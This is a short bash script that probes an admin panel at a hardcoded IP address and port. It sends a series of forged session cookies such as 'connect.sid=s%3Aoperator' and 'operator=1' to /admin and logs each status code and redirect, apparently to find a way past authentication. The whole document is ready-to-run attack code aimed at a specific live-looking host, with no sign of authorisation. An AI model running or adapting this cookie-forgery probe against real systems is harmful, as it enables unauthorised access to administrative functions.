#!/bin/bash
B=http://89.108.127.99:15248
for C in 'connect.sid=s%3Aoperator' 'connect.sid=operator' 'session=operator' 'connect.sid=s%3A%7B%22user%22%3A%22operator%22%7D' 'connect.sid=s%3Aadmin.junk' 'operator=1'; do
  sleep 0.3
  printf '%s -> %s\n' "$C" "$(curl -s -m 8 -o /tmp/ast/ck -w '%{http_code} redirect=%{redirect_url}' -H "Cookie: $C" "$B/admin")"
done
echo DONE
